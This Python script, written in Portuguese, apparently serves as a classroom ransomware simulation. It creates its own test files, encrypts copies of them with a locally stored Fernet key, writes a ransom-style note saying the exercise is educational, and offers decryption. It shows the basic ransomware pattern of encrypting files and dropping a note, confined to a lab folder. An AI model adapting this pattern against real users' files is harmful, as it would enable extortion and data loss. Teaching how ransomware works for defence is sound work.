from pathlib import Path
from cryptography.fernet import Fernet

PASTA = Path("laboratorio_ransomware")
PASTA.mkdir(exist_ok=True)

CHAVE_FILE = Path("chave.key")

# Criar arquivos de teste
for i in range(1, 4):
    arquivo = PASTA / f"documento_{i}.txt"
    if not arquivo.exists():
        arquivo.write_text(
            f"Conteudo confidencial de teste {i}",
            encoding="utf-8"
        )

# Gerar ou carregar chave
if CHAVE_FILE.exists():
    chave = CHAVE_FILE.read_bytes()
else:
    chave = Fernet.generate_key()
    CHAVE_FILE.write_bytes(chave)

fernet = Fernet(chave)

def criptografar():
    for arquivo in PASTA.glob("*.txt"):
        if arquivo.name == "LEIA-ME.txt":
            continue

        conteudo = arquivo.read_bytes()
        criptografado = fernet.encrypt(conteudo)

        destino = arquivo.with_suffix(".enc")
        destino.write_bytes(criptografado)

        print(f"[+] Criptografado: {arquivo.name}")

    mensagem = """
    SIMULACAO DE RANSOMWARE

    Seus arquivos de teste foram criptografados.

    Este e um laboratorio educacional.
    Nenhum pagamento e necessario.

    Utilize a chave local para recuperar os arquivos.
    """

    (PASTA / "LEIA-ME.txt").write_text(
        mensagem, encoding="utf-8"
    )

    print("[+] Mensagem de resgate criada.")

def descriptografar():
    for arquivo in PASTA.glob("*.enc"):
        conteudo = arquivo.read_bytes()
        original = fernet.decrypt(conteudo)

        destino = arquivo.with_suffix(".recuperado.txt")
        destino.write_bytes(original)

        print(f"[+] Recuperado: {destino.name}")

while True:
    print("\n=== RANSOMWARE SIMULADO ===")
    print("1 - Criptografar")
    print("2 - Descriptografar")
    print("3 - Sair")

    opcao = input("Escolha: ")

    if opcao == "1":
        criptografar()
    elif opcao == "2":
        descriptografar()
    elif opcao == "3":
        break
    else:
        print("Opcao invalida.")
